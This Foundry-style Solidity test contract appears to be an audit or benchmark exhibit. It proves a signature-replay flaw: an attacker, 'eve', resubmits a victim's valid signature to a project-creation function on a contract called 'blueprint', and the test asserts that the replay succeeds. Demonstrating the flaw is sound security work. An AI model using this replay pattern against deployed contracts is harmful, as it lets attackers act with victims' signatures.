// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_562_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address alice = vm.addr(0xA11CE);
        address eve = address(0xE7E);
        _victim(alice);
        _attacker(eve);

        bytes32 pid = keccak256("replay-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Alice legitimately submits once.
        vm.prank(alice);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);

        // Eve replays the exact same signature; should be blocked by newProject.
        vm.prank(eve);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector, pid, rec, url, sig
            )
        );
        assertTrue(ok, "replay spam succeeded");
    }
}
